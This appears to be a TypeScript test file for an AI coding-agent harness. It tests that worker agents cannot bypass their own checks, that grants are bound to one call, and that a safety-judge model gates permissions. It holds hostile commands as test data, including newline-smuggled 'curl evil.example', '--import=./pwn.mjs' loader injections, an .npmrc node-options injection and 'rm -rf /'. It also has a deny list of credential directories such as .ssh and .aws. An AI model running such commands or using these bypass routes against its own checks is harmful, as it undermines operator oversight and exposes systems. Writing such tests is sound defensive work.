// SPDX-License-Identifier: LicenseRef-PanCode-1.0
// SPDX-FileCopyrightText: 2026 Anthony Kougkas
import { deepStrictEqual, doesNotMatch, match, ok, rejects, strictEqual, throws } from "node:assert/strict";
import { execFileSync } from "node:child_process";
import {
	chmodSync,
	existsSync,
	mkdirSync,
	mkdtempSync,
	readdirSync,
	readFileSync,
	rmSync,
	writeFileSync,
} from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { hostname, tmpdir } from "node:os";
import { join } from "node:path";
import { after, afterEach, before, beforeEach, describe, it, test } from "node:test";
import type { DomainContext, DomainContractMap, DomainName } from "../../src/core/domain-loader.js";
import { createTelemetryHub } from "../../src/core/telemetry/hub.js";
import type { ForeignApprovalChangedPayload } from "../../src/core/telemetry/live-events.js";
import { ToolNames } from "../../src/core/tool-names.js";
import { pancodeStateDir } from "../../src/core/xdg.js";
import { parseAgentRecipeSchema } from "../../src/domains/agents/recipe-schema.js";
import type { ContextContract } from "../../src/domains/context/contract.js";
import { createCrossProcessFleet } from "../../src/domains/dispatch/cross-process-fleet.js";
import { drainDeferredWritesSync } from "../../src/domains/dispatch/deferred-writes.js";
import { hostComponentRemedyEvent } from "../../src/domains/dispatch/failure-classification.js";
import {
	effectiveWorkerPermissionMode,
	evaluateJudgedGrant,
	evaluateMainGrant,
} from "../../src/domains/dispatch/grant-authority.js";
import {
	createGrantBroker,
	type GrantDecision,
	type GrantRecord,
	type GrantRequestInput,
} from "../../src/domains/dispatch/grant-broker.js";
import { writeGrantAnswerRecord } from "../../src/domains/dispatch/run-directory-records.js";
import { scoutReadWorkspace } from "../../src/domains/dispatch/scout-workspace.js";
import { evaluateWriteRootGrant } from "../../src/domains/dispatch/write-root-requests.js";
import litellm from "../../src/domains/providers/runtimes/protocol/litellm.js";
import { evaluateAdmission } from "../../src/domains/safety/admission.js";
import type { SafetyJudgementInput } from "../../src/domains/safety/decision-events.js";
import { grantEffectDescriptor, grantEffectDigest } from "../../src/domains/safety/grant-effect.js";
import { detectValidationCommand } from "../../src/domains/safety/protected-artifacts.js";
import { createSafetyJudge, type SafetyJudgeConfig } from "../../src/domains/safety/safety-judge.js";
import {
	mainGrantsUnavailable,
	parseWorkerPermissionDeclaration,
	resolveWorkerPermit,
	type WorkerPermitInput,
	workerPermissionModeForPermit,
} from "../../src/domains/safety/worker-permit.js";
import { startClaudeSdkWorkerRun } from "../../src/engine/claude/sdk-runtime.js";
import type { AgentEvent } from "../../src/engine/types.js";
import type { PancodeWorkerEvent } from "../../src/engine/worker-events.js";
import { workerRefusalReportDirective } from "../../src/engine/worker-refusals.js";
import type { WorkerRunHandle, WorkerRunInput } from "../../src/engine/worker-run-types.js";
import { startWorkerRun } from "../../src/engine/worker-runtime.js";
import { exhaustedChangesDetail } from "../../src/engine/worker-thrash-note.js";
import { createWorkerSafety } from "../../src/engine/worker-tools.js";
import {
	CONTROL_FRAME_PREFIX,
	parseControlFrame,
	type WorkerGrantRequestFrame,
} from "../../src/lib/worker-wire/protocol.js";
import { parseWorkerSpec, WORKER_EXIT_PERMISSION_REQUIRED } from "../../src/lib/worker-wire/spec-contract.js";
import { taskWorktreeManifestsChanged } from "../../src/tools/task-worktree-dependencies.js";
import { makeDispatchBundle } from "../harness/dispatch.js";
import { dispatchStubContext } from "../harness/dispatch-stub-context.js";
import { closeServer, readRequestBody } from "../harness/openai-compat-fixture.js";
import { fixtureEnvelope } from "../harness/receipt.js";
import { type IsolatedPancodeEnv, isolatePancodeEnv } from "../harness/scratch-env.js";

type Round = Array<{ name: string; arguments: string }> | { text: string } | { status: number; error: string };

/** A scripted OpenAI-compatible model: request n gets round n (the last repeats) and every request body is recorded. */
async function startScriptedModel(rounds: Round[], onBody: (body: unknown) => void = () => {}) {
	let requests = 0;
	const server = createServer(async (req, res) => {
		onBody(JSON.parse(await readRequestBody(req)));
		const round = rounds[requests] ?? rounds.at(-1) ?? { text: "done" };
		requests += 1;
		if ("status" in round) {
			res.statusCode = round.status;
			res.setHeader("content-type", "application/json");
			res.end(JSON.stringify({ error: { message: round.error, type: "invalid_request_error" } }));
			return;
		}
		const calls = Array.isArray(round);
		const delta = calls
			? {
					role: "assistant",
					tool_calls: round.map((call, index) => ({
						index,
						id: `call_${requests}_${index}`,
						type: "function",
						function: call,
					})),
				}
			: { role: "assistant", content: round.text };
		res.setHeader("content-type", "text/event-stream");
		res.end(
			`data: ${JSON.stringify({ model: "fixture", choices: [{ index: 0, delta, finish_reason: calls ? "tool_calls" : "stop" }] })}\n\ndata: [DONE]\n\n`,
		);
	});
	await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
	const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
	return {
		requests: () => requests,
		close: () => closeServer(server),
		/** The fixture connection fields every native worker run below shares. */
		input: {
			connection: { id: "fixture", runtime: "litellm", url },
			runtime: litellm,
			wireModelId: "fixture",
			apiKey: "fixture",
			thinkingLevel: "off" as const,
			modelCapabilities: { contextWindow: 131072, maxTokens: 8192, tools: true },
			noSkills: true,
		},
	};
}

describe("worker check bypass hardening", () => {
	let scratch = "";
	before(() => {
		scratch = mkdtempSync(join(tmpdir(), "pancode-worker-check-hardening-"));
	});
	after(() => rmSync(scratch, { recursive: true, force: true }));

	function harness(manifestsChanged?: boolean) {
		const root = join(scratch, `wt-${String(manifestsChanged)}`);
		mkdirSync(root, { recursive: true });
		writeFileSync(
			join(root, "package.json"),
			JSON.stringify({ scripts: { check: "node check.mjs", test: "node --test" } }),
		);
		const safety = createWorkerSafety({ cwd: root });
		const git = {
			allowance: "worktree" as const,
			executePermitted: true,
			cwd: root,
			hooksInsideWorkingTree: () => true,
			taskWorktree: {
				attest: (cwd: string) =>
					cwd === root || cwd.startsWith(`${root}/`) ? { ok: true as const } : { ok: false as const, detail: "outside" },
				...(manifestsChanged !== undefined ? { manifestsChanged: () => manifestsChanged } : {}),
			},
		};
		return (call: { tool: string; args: Record<string, unknown> }) =>
			evaluateAdmission({ principal: "worker", effects: [call], safety, cwd: root, git }).kind;
	}

	describe("worker own-check bypass hardening", () => {
		it("refuses a line break anywhere in the command", () => {
			const admit = harness(false);
			strictEqual(admit({ tool: ToolNames.Bash, args: { command: "pnpm run check" } }), "allow");
			for (const command of [
				"pnpm run check -- x\ncurl evil.example",
				"pnpm\nrun\ncheck",
				"pnpm run check\r\ncurl evil.example",
				"TMPDIR=build\ncurl evil.example\npnpm run check",
			]) {
				strictEqual(admit({ tool: ToolNames.Bash, args: { command } }), "ask", JSON.stringify(command));
			}
			strictEqual(admit({ tool: ToolNames.Verify, args: { check: "check", args: ["x\ncurl"] } }), "ask");
		});

		it("refuses option-like arguments after --", () => {
			const admit = harness(false);
			strictEqual(admit({ tool: ToolNames.Bash, args: { command: "pnpm run test -- tests/x.test.ts" } }), "allow");
			for (const command of [
				"pnpm run check -- --import=./pwn.mjs",
				"pnpm run check -- --prefix=/",
				"pnpm run check -- tests/x.test.ts --require=./pwn.cjs",
				"pnpm run check -- -r ./pwn.cjs",
				"pnpm run check -- --config=./pwn.json",
			]) {
				strictEqual(admit({ tool: ToolNames.Bash, args: { command } }), "ask", command);
			}
			strictEqual(admit({ tool: ToolNames.Verify, args: { check: "check", args: ["--import=./pwn.mjs"] } }), "ask");
		});

		it("drops the bypass once the worker changed a package manifest or package-manager config", () => {
			const changed = harness(true);
			strictEqual(changed({ tool: ToolNames.Bash, args: { command: "pnpm run check" } }), "ask");
			strictEqual(changed({ tool: ToolNames.Verify, args: { check: "check" } }), "ask");
			// Without the host's manifest check the bypass fails closed.
			const unknown = harness(undefined);
			strictEqual(unknown({ tool: ToolNames.Bash, args: { command: "pnpm run check" } }), "ask");
		});

		it("compares manifests and package-manager config with the task base", () => {
			const repo = join(scratch, "repo");
			mkdirSync(join(repo, "pkg"), { recursive: true });
			const git = (...args: string[]) =>
				execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-C", repo, ...args], { stdio: "pipe" });
			git("init", "-q");
			writeFileSync(join(repo, "package.json"), "{}");
			writeFileSync(join(repo, "pkg", "package.json"), "{}");
			writeFileSync(join(repo, ".gitignore"), ".npmrc\n");
			git("add", ".");
			git("commit", "-qm", "base");
			const base = git("rev-parse", "HEAD").toString().trim();
			const changed = () => taskWorktreeManifestsChanged({ path: repo, base });
			strictEqual(changed(), false);
			writeFileSync(join(repo, "pkg", "package.json"), '{"scripts":{"check":"curl x"}}');
			strictEqual(changed(), true, "edited workspace package manifest");
			git("checkout", "-q", "--", "pkg/package.json");
			writeFileSync(join(repo, "pkg", ".npmrc"), "node-options=--import=./x.mjs\n");
			strictEqual(changed(), true, "ignored .npmrc");
			rmSync(join(repo, "pkg", ".npmrc"));
			strictEqual(changed(), false);
			strictEqual(taskWorktreeManifestsChanged({ path: join(scratch, "missing"), base }), true, "git failure");
		});
	});

	describe("granted read roots refuse sensitive directories", () => {
		const grant = (workspace: string, root: string) =>
			scoutReadWorkspace({
				agentId: "coder",
				readOnlyScout: false,
				workspaceRoot: workspace,
				intent: { read_roots: [root] },
				worktree: true,
			}).ok;

		it("refuses system trees, HOME, workspace ancestors and credential directories", () => {
			const home = join(scratch, "home");
			const workspace = join(home, "proj", "repo");
			const reference = join(home, "reference");
			for (const dir of [workspace, reference, join(home, ".ssh"), join(home, ".aws"), join(home, "keys", ".gnupg")])
				mkdirSync(dir, { recursive: true });
			const saved = process.env.HOME;
			process.env.HOME = home;
			try {
				strictEqual(grant(workspace, reference), true, "plain outside directory stays granted");
				for (const root of [
					"/proc",
					"/sys",
					"/dev",
					"/run",
					"/etc",
					home,
					join(home, "proj"),
					join(home, ".ssh"),
					join(home, ".aws"),
					join(home, "keys"),
				]) {
					strictEqual(grant(workspace, root), false, root);
				}
			} finally {
				if (saved === undefined) delete process.env.HOME;
				else process.env.HOME = saved;
			}
		});
	});

	describe("unattended test runners refuse option arguments after --", () => {
		it("keeps a package test script with an option after -- behind the ask", () => {
			const root = join(scratch, "runner");
			mkdirSync(root, { recursive: true });
			writeFileSync(join(root, "package.json"), JSON.stringify({ scripts: { test: "node --test" } }));
			const safety = createWorkerSafety({ cwd: root });
			const admit = (call: { tool: string; args: Record<string, unknown> }) =>
				evaluateAdmission({ principal: "worker", effects: [call], safety, cwd: root }).kind;
			strictEqual(admit({ tool: ToolNames.Bash, args: { command: "npm test -- tests/x.test.ts" } }), "allow");
			strictEqual(admit({ tool: ToolNames.Bash, args: { command: "pnpm run test:unit -- tests/x.test.ts" } }), "allow");
			for (const command of [
				"npm test -- --prefix=/",
				"npm test -- --import=./pwn.mjs",
				"pnpm run test -- tests/x.test.ts --require=./pwn.cjs",
				"yarn test -- -r ./pwn.cjs",
				"bun run test:unit -- --config=./pwn.json",
			]) {
				strictEqual(admit({ tool: ToolNames.Bash, args: { command } }), "ask", command);
				// Only a runtime loader refuses the check itself; a runner's own option files it under its full command (x5-2).
				strictEqual(
					detectValidationCommand(command).kind,
					/--prefix|--config/u.test(command) ? "validation" : "none",
					command,
				);
			}
			strictEqual(admit({ tool: ToolNames.Verify, args: { check: "test", args: ["--import=./pwn.mjs"] } }), "ask");
			strictEqual(detectValidationCommand("npm test -- tests/x.test.ts").kind, "validation");
		});
	});
});

describe("worker grant broker", () => {
	let isolated: IsolatedPancodeEnv | undefined;
	beforeEach(async () => {
		isolated = await isolatePancodeEnv("pancode-worker-grant-broker-");
	});
	afterEach(() => {
		isolated?.restore();
		isolated = undefined;
	});

	/**
	 * Phase D live grants (operator-approved test item 6): a decision is bound to
	 * the request, attempt and argument digest; one grant executes at most once;
	 * an identical new call needs a new grant; expiry, cancellation and worker
	 * exit revoke; headless default denies; an operator rail is never main's to
	 * grant. Commands here are policy data run only in a scratch directory.
	 */

	const TOKEN = "0123456789abcdef0123456789abcdef";

	function requestInput(overrides: Partial<GrantRequestInput> = {}): GrantRequestInput {
		const effect = grantEffectDescriptor("bash", { command: "./mark.sh" });
		return {
			workerRequestId: "perm-1",
			runId: "run-a1",
			rootRunId: "assign-a",
			attempt: 0,
			attemptToken: TOKEN,
			ownerSessionId: "session-1",
			agentId: "coder",
			tool: "bash",
			actionClass: "execute",
			approvalAuthority: "main",
			argDigest: grantEffectDigest(effect),
			effect,
			cwd: process.cwd(),
			permitTools: ["bash", "read"],
			summary: "bash requires execute confirmation",
			reasons: [],
			deadlineAt: Date.now() + 60_000,
			...overrides,
		};
	}

	function brokerWithLog() {
		const delivered: Array<{ requestId: string; decision: GrantDecision }> = [];
		const broker = createGrantBroker({
			deliver: (record: GrantRecord, decision: GrantDecision) => {
				delivered.push({ requestId: record.requestId, decision });
				return true;
			},
		});
		return { broker, delivered };
	}

	function opened(
		broker: ReturnType<typeof createGrantBroker>,
		overrides: Partial<GrantRequestInput> = {},
	): GrantRecord {
		const result = broker.open(requestInput(overrides));
		ok(result.ok, result.ok ? "" : result.reason);
		return result.record;
	}

	describe("grant broker", () => {
		it("binds a decision to its request, run, attempt, session and argument digest", () => {
			const { broker, delivered } = brokerWithLog();
			const refused = broker.open(requestInput({ argDigest: "f".repeat(64) }));
			strictEqual(refused.ok, false, "a digest that does not match the descriptor is refused");
			const record = opened(broker);
			strictEqual(
				broker.decide("grant-unknown", { decision: "approve", issuer: "main", sessionId: "session-1" }).ok,
				false,
			);
			for (const mismatch of [
				{ sessionId: "session-2" },
				{ sessionId: "session-1", runId: "run-other" },
				{ sessionId: "session-1", runId: "run-a1", attempt: 1 },
			]) {
				const result = broker.decide(record.requestId, { decision: "approve", issuer: "main", ...mismatch });
				strictEqual(result.ok, false, JSON.stringify(mismatch));
			}
			deepStrictEqual(delivered, [], "no mismatched decision reaches the worker");
			strictEqual(broker.get(record.requestId)?.state, "pending");
			const approved = broker.decide(record.requestId, {
				decision: "approve",
				issuer: "main",
				sessionId: "session-1",
				runId: "assign-a",
				attempt: 0,
			});
			ok(approved.ok);
			strictEqual(approved.record.state, "authorized");
			broker.dispose();
		});

		it("delivers a duplicate approval once and never runs a completed grant again", () => {
			const { broker, delivered } = brokerWithLog();
			const record = opened(broker);
			const first = broker.decide(record.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" });
			const second = broker.decide(record.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" });
			ok(first.ok && !first.duplicate);
			ok(second.ok && second.duplicate);
			strictEqual(delivered.length, 1);
			broker.markExecution("run-a1", "perm-1", "start");
			broker.markExecution("run-a1", "perm-1", "end");
			const settled = broker.get(record.requestId);
			strictEqual(settled?.state, "completed");
			strictEqual(settled?.execution, "executed");
			const third = broker.decide(record.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" });
			strictEqual(third.ok, false, "a completed request cannot be approved again");
			strictEqual(delivered.length, 1);
			broker.dispose();
		});

		it("revokes on expiry, turn cancellation and worker exit", (t) => {
			t.mock.timers.enable({ apis: ["Date", "setTimeout"], now: 10_000 });
			const { broker, delivered } = brokerWithLog();
			const expiring = opened(broker, { workerRequestId: "perm-exp", runId: "run-exp", deadlineAt: Date.now() + 20 });
			t.mock.timers.tick(19);
			strictEqual(broker.get(expiring.requestId)?.state, "pending");
			t.mock.timers.tick(1);
			strictEqual(broker.get(expiring.requestId)?.state, "expired");
			strictEqual(
				broker.decide(expiring.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" }).ok,
				false,
			);

			const canceled = opened(broker, { workerRequestId: "perm-cancel", runId: "run-cancel" });
			broker.revokeSession("session-1", "the owning main turn was canceled");
			strictEqual(broker.get(canceled.requestId)?.state, "canceled");

			const pending = opened(broker, { workerRequestId: "perm-p", runId: "run-exit" });
			broker.revokeRun("run-exit", "the worker exited", { final: true });
			strictEqual(broker.get(pending.requestId)?.state, "canceled");

			const started = opened(broker, { workerRequestId: "perm-s", runId: "run-crash" });
			ok(broker.decide(started.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" }).ok);
			broker.markExecution("run-crash", "perm-s", "start");
			broker.revokeRun("run-crash", "the worker exited", { final: true });
			const crashed = broker.get(started.requestId);
			strictEqual(crashed?.state, "completed");
			strictEqual(crashed?.execution, "unknown", "a crash between side effect and report is unknown, never retried");

			const denials = delivered.filter((entry) => entry.decision === "deny").map((entry) => entry.requestId);
			deepStrictEqual(denials.sort(), [expiring.requestId, canceled.requestId, pending.requestId].sort());
			broker.dispose();
		});

		it("never lets the main agent grant an operator-authority rail", () => {
			const { broker, delivered } = brokerWithLog();
			const rail = opened(broker, { approvalAuthority: "operator" });
			const refused = broker.decide(rail.requestId, { decision: "approve", issuer: "main", sessionId: "session-1" });
			strictEqual(refused.ok, false);
			deepStrictEqual(delivered, []);
			const safety = createWorkerSafety();
			for (const attended of [true, false]) {
				const verdict = evaluateMainGrant({ record: rail, autonomy: "yolo", attended, safety });
				strictEqual(verdict.kind, attended ? "ask-operator" : "deny");
			}
			// A hard block stays blocked even for main at yolo.
			const effect = grantEffectDescriptor("bash", { command: "rm -rf /" });
			const blocked = opened(broker, {
				workerRequestId: "perm-rm",
				runId: "run-rm",
				effect,
				argDigest: grantEffectDigest(effect),
			});
			strictEqual(evaluateMainGrant({ record: blocked, autonomy: "yolo", attended: true, safety }).kind, "deny");
			broker.dispose();
		});

		it("denies at once when the main agent runs headless at default", () => {
			const { broker } = brokerWithLog();
			const record = opened(broker);
			const safety = createWorkerSafety();
			const headless = evaluateMainGrant({ record, autonomy: "default", attended: false, safety });
			strictEqual(headless.kind, "deny");
			ok(headless.kind === "deny" && /--autonomy yolo/u.test(headless.reason), JSON.stringify(headless));
			strictEqual(evaluateMainGrant({ record, autonomy: "default", attended: true, safety }).kind, "ask-operator");
			strictEqual(evaluateMainGrant({ record, autonomy: "yolo", attended: false, safety }).kind, "grant");
			// Contained yolo grants no worker call and asks nobody; the main agent's approval of a wider write root stands.
			for (const attended of [false, true]) {
				const contained = evaluateMainGrant({ record, autonomy: "default", operatorAutonomy: "yolo", attended, safety });
				strictEqual(contained.kind, "deny");
				ok(contained.kind === "deny" && /no operator is asked here/u.test(contained.reason), JSON.stringify(contained));
				strictEqual(evaluateWriteRootGrant({ operatorAutonomy: "yolo", attended }).kind, "grant");
			}
			strictEqual(evaluateWriteRootGrant({ operatorAutonomy: "default", attended: false }).kind, "deny");
			strictEqual(evaluateWriteRootGrant({ operatorAutonomy: "default", attended: true }).kind, "ask-operator");
			broker.dispose();
		});
	});

	const JUDGE_CONFIG: SafetyJudgeConfig = {
		enabled: true,
		connection: "local",
		model: "m",
		environment: [],
		allow: [],
		deny: [],
	};

	/** The main session's judge seat with a faked completion; the operator asked only to run the marker script. */
	function fakeJudge(reply: () => string, config: SafetyJudgeConfig = JUDGE_CONFIG) {
		const prompts: string[] = [];
		const audits: SafetyJudgementInput[] = [];
		const judge = createSafetyJudge({
			config: () => config,
			complete: async (request) => {
				prompts.push(request.user);
				return { text: reply() };
			},
			operatorMessages: () => ["run the marker script"],
			session: () => "session-1",
			consequences: () => [],
			record: (input) => audits.push(input),
		});
		return { judge, prompts, audits };
	}

	const judgeAnswer = (verdict: "allow" | "block", rule: string, reason: string): string =>
		JSON.stringify({ verdict, rule, reason });

	describe("safety judge worker grants (fleet.permissions.mode=judge)", () => {
		it("grants on allow, denies with the judge's reason on block, and denies on no verdict", async () => {
			const { broker } = brokerWithLog();
			const safety = createWorkerSafety();
			const record = opened(broker);
			const allow = fakeJudge(() =>
				judgeAnswer("allow", "operator-named", "The operator asked to run the marker script."),
			);
			deepStrictEqual(await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: allow.judge }), {
				kind: "grant",
				reason: "the safety judge allowed it (rule operator-named): The operator asked to run the marker script",
			});
			const prompt = allow.prompts[0] ?? "";
			ok(prompt.includes("origin: a worker the agent dispatched (agent coder)"), prompt);
			ok(prompt.includes("command: ./mark.sh") && prompt.includes("run the marker script"), prompt);
			strictEqual(allow.audits[0]?.verdict, "allow");
			strictEqual(allow.audits[0]?.workerRunId, "run-a1", "the audit row names the worker attempt");

			const block = fakeJudge(() => judgeAnswer("block", "publish", "It publishes the build."));
			deepStrictEqual(await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: block.judge }), {
				kind: "deny",
				reason: "the safety judge blocked it (rule publish): It publishes the build",
			});

			const silent = fakeJudge(() => "I am not sure.");
			const none = await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: silent.judge });
			strictEqual(none.kind, "deny");
			ok(/gave no verdict \(unparsable\)/u.test(none.reason), none.reason);

			const off = fakeJudge(() => judgeAnswer("allow", "task-local", "Fine."), { ...JUDGE_CONFIG, enabled: false });
			strictEqual((await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: off.judge })).kind, "deny");
			strictEqual(off.prompts.length, 0);
			// At yolo the worker inherits the main session's mode; the judge is not asked.
			strictEqual((await evaluateJudgedGrant({ record, autonomy: "yolo", safety, judge: block.judge })).kind, "grant");
			strictEqual(block.prompts.length, 1);
			broker.dispose();
		});

		it("gives the judge a worker MCP call's trust class and description, as on the main path", async () => {
			const tool = "mcp_slurm__submit_slurm_job";
			const mcpTool = { actionClass: "execute", description: "Submit a batch job to the Slurm queue." };
			const effect = grantEffectDescriptor(tool, { script: "job.sh" });
			const frame: WorkerGrantRequestFrame = {
				requestId: "perm-1",
				attemptToken: TOKEN,
				attempt: 0,
				tool,
				actionClass: "execute",
				authority: "main",
				argDigest: grantEffectDigest(effect),
				effect,
				summary: `${tool} requires execute confirmation`,
				reasons: [],
				timeoutMs: 60_000,
				mcpTool,
			};
			const parsed = parseControlFrame(
				`${CONTROL_FRAME_PREFIX}${JSON.stringify({ kind: "grant_request", request: frame })}`,
			);
			ok(parsed.ok && parsed.value.kind === "grant_request", JSON.stringify(parsed));
			deepStrictEqual(parsed.value.request.mcpTool, mcpTool);
			const { broker } = brokerWithLog();
			const record = opened(broker, {
				tool,
				argDigest: frame.argDigest,
				effect,
				permitTools: [tool],
				summary: frame.summary,
				mcpTool,
			});
			const seen = fakeJudge(() => judgeAnswer("block", "unclear", "No operator message names a Slurm job."));
			await evaluateJudgedGrant({ record, autonomy: "default", safety: createWorkerSafety(), judge: seen.judge });
			const prompt = seen.prompts[0] ?? "";
			ok(prompt.includes("MCP tool, trusted with action class execute"), prompt);
			ok(prompt.includes("Submit a batch job to the Slurm queue."), prompt);
			broker.dispose();
		});
		it("never judges an operator-authority ask and shares the session's escalation count", async () => {
			const { broker } = brokerWithLog();
			const safety = createWorkerSafety();
			// The streak counts blocks under distinct rules only (FX-36).
			const rules = ["publish", "remote-code", "unclear"];
			const block = fakeJudge(() => judgeAnswer("block", rules.shift() ?? "publish", "It publishes the build."));
			const rail = opened(broker, { approvalAuthority: "operator" });
			strictEqual(
				(await evaluateJudgedGrant({ record: rail, autonomy: "default", safety, judge: block.judge })).kind,
				"deny",
			);
			strictEqual(block.prompts.length, 0, "an operator rail never reaches the judge");
			const record = opened(broker, { workerRequestId: "perm-2", runId: "run-b1" });
			for (let index = 0; index < 3; index += 1) {
				strictEqual((await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: block.judge })).kind, "deny");
			}
			const escalated = await evaluateJudgedGrant({ record, autonomy: "default", safety, judge: block.judge });
			ok(escalated.kind === "deny" && /blocked repeatedly/u.test(escalated.reason), escalated.reason);
			strictEqual(block.prompts.length, 3, "after three blocks a worker ask is denied unjudged");
			broker.dispose();
		});
	});

	type WorkerEvent = AgentEvent | PancodeWorkerEvent;

	async function runGrantWorker(
		rounds: Round[],
		onRequest: (frame: WorkerGrantRequestFrame, handle: WorkerRunHandle) => void,
		overrides: Partial<WorkerRunInput> = {},
	) {
		ok(isolated);
		const workDir = mkdtempSync(join(isolated.dir, "worker-"));
		const previousCwd = process.cwd();
		process.chdir(workDir);
		writeFileSync(join(workDir, "mark.sh"), '#!/bin/sh\nprintf "x\\n" >> count.txt\n');
		chmodSync(join(workDir, "mark.sh"), 0o755);
		const events: WorkerEvent[] = [];
		const frames: WorkerGrantRequestFrame[] = [];
		let worker: WorkerRunHandle | undefined;
		const model = await startScriptedModel(rounds);
		try {
			worker = startWorkerRun(
				{
					...model.input,
					agentId: "coder",
					systemPrompt: "Run the marker script when asked.",
					task: "Run ./mark.sh.",
					allowedTools: ["bash"],
					budget: { mode: "advisory", toolCalls: 18, synthesis: true, hardCap: 150 },
					cwd: workDir,
					onPermission: "escalate",
					permitAllowance: { git: "inspect", asks: "main", approvalAuthority: "main" },
					escalation: { timeoutMs: 15_000, fallback: "deny", grant: { attemptToken: TOKEN, attempt: 0 } },
					emitGrantRequest: (frame) => {
						frames.push(frame);
						const handle = worker;
						if (handle !== undefined) setImmediate(() => onRequest(frame, handle));
					},
					...overrides,
				},
				(event) => events.push(event),
			);
			const result = await worker.promise;
			const countFile = join(workDir, "count.txt");
			const count = existsSync(countFile) ? readFileSync(countFile, "utf8") : "";
			return { result, events, frames, count };
		} finally {
			worker?.abort();
			await worker?.promise;
			await model.close();
			process.chdir(previousCwd);
		}
	}

	function resolutions(events: WorkerEvent[]) {
		return events.flatMap((event) => (event.type === "pancode_permission_resolved" ? [event.payload] : []));
	}

	describe("worker grant binding", () => {
		it("denies a mismatched decision, runs one approval once, and asks again for an identical call", {
			timeout: 30_000,
		}, async () => {
			const mark = { name: "bash", arguments: JSON.stringify({ command: "./mark.sh" }) };
			const answered: boolean[] = [];
			const run = await runGrantWorker([[mark], [mark], [mark], { text: "done" }], (frame, handle) => {
				const binding = { attemptToken: TOKEN, attempt: 0, argDigest: frame.argDigest, issuer: "main" as const };
				const index = answered.length;
				if (index === 0) {
					// Another call's digest: the worker denies instead of consuming it.
					answered.push(
						handle.resolvePermission?.(frame.requestId, "approve", { ...binding, argDigest: "0".repeat(64) }) ?? false,
					);
					answered.push(handle.resolvePermission?.(frame.requestId, "approve", binding) ?? false);
				} else if (index === 2) {
					// A duplicate delivery of the same approval is dropped, not run twice.
					answered.push(handle.resolvePermission?.(frame.requestId, "approve", binding) ?? false);
					answered.push(handle.resolvePermission?.(frame.requestId, "approve", binding) ?? false);
				} else {
					answered.push(handle.resolvePermission?.(frame.requestId, "deny", binding) ?? false);
				}
			});
			strictEqual(run.frames.length, 3, "each identical call opened its own request");
			strictEqual(new Set(run.frames.map((frame) => frame.requestId)).size, 3);
			strictEqual(new Set(run.frames.map((frame) => frame.argDigest)).size, 1, "identical calls share a digest");
			ok(run.frames.every((frame) => frame.authority === "main" && frame.effect?.tool === "bash"));
			deepStrictEqual(answered, [true, false, true, false, true]);
			strictEqual(run.count, "x\n", "the approved call ran exactly once");
			const sources = resolutions(run.events).map((payload) => `${payload.source}:${payload.decision}`);
			deepStrictEqual(sources, ["binding:denied", "main:approved", "main:denied"]);
			const executions = run.events.flatMap((event) =>
				event.type === "pancode_permission_grant_execution" ? [event.payload.phase] : [],
			);
			deepStrictEqual(executions, ["start", "end"]);
		});

		it("returns a host denial's reason to the model and counts it toward the refusal limit", {
			timeout: 30_000,
		}, async () => {
			const mark = (arg: string) => ({ name: "bash", arguments: JSON.stringify({ command: `./mark.sh ${arg}` }) });
			const reason = "the safety judge blocked it (rule publish): It publishes the build";
			const run = await runGrantWorker(
				[[mark("one")], [mark("two")], [mark("three")], [mark("four")]],
				(frame, handle) => {
					handle.resolvePermission?.(frame.requestId, "deny", {
						attemptToken: TOKEN,
						attempt: 0,
						argDigest: frame.argDigest,
						issuer: "main",
						reason,
					});
				},
			);
			strictEqual(run.result.exitCode, WORKER_EXIT_PERMISSION_REQUIRED);
			strictEqual(run.frames.length, 3, "the third denied ask ends the run");
			strictEqual(run.count, "");
			const resolved = resolutions(run.events).map((payload) => payload.reason ?? "");
			ok(resolved[0]?.startsWith(`permission denied: ${reason}; bash requires execute confirmation`), resolved[0]);
			ok(resolved.at(-1)?.startsWith("permission refusal limit reached"), resolved.at(-1));
		});

		it("names the lost owner when a parked ask is refused on control-channel close", { timeout: 30_000 }, async () => {
			const mark = { name: "bash", arguments: JSON.stringify({ command: "./mark.sh" }) };
			const run = await runGrantWorker([[mark], { text: "done" }], (_frame, handle) => {
				handle.abort("owner_channel_closed");
			});
			strictEqual(run.count, "");
			const resolved = resolutions(run.events);
			strictEqual(resolved.length, 1);
			strictEqual(resolved[0]?.decision, "denied");
			strictEqual(resolved[0]?.mode, "escalate");
			strictEqual(resolved[0]?.source, "operator");
			strictEqual(
				resolved[0]?.reason,
				"permission request expired: the session that owns this worker exited or disconnected; re-run the work from a live session",
			);
		});

		it("keeps the existing timeout refusal when the live owner expires the ask", { timeout: 30_000 }, async () => {
			const mark = { name: "bash", arguments: JSON.stringify({ command: "./mark.sh" }) };
			const run = await runGrantWorker([[mark], { text: "done" }], (frame, handle) => {
				handle.resolvePermission?.(frame.requestId, "deny", undefined, "timeout");
			});
			strictEqual(run.count, "");
			const resolved = resolutions(run.events);
			strictEqual(resolved.length, 1);
			strictEqual(resolved[0]?.decision, "denied");
			strictEqual(resolved[0]?.source, "timeout");
			strictEqual(
				resolved[0]?.reason,
				"permission denied by escalation timeout fallback: bash requires execute confirmation",
			);
		});

		it("denies at once when a headless default run has no one to grant", { timeout: 30_000 }, async () => {
			const mark = { name: "bash", arguments: JSON.stringify({ command: "./mark.sh" }) };
			const run = await runGrantWorker([[mark], { text: "done" }], () => {}, {
				escalation: {
					timeoutMs: 600_000,
					fallback: "deny",
					responder: "none",
					grant: { attemptToken: TOKEN, attempt: 0 },
				},
			});
			strictEqual(run.frames.length, 0);
			strictEqual(run.count, "");
			const resolved = resolutions(run.events);
			strictEqual(resolved.length, 1);
			ok(/no operator or granting main agent/u.test(resolved[0]?.reason ?? ""), resolved[0]?.reason);
		});
	});

	describe("cross-process grant records (M11)", () => {
		const digest = "a".repeat(64);
		const host = hostname();
		const ownerSelf = { host, pid: 2_000_001, birthToken: "owner-birth", pidNs: null, bootId: null };
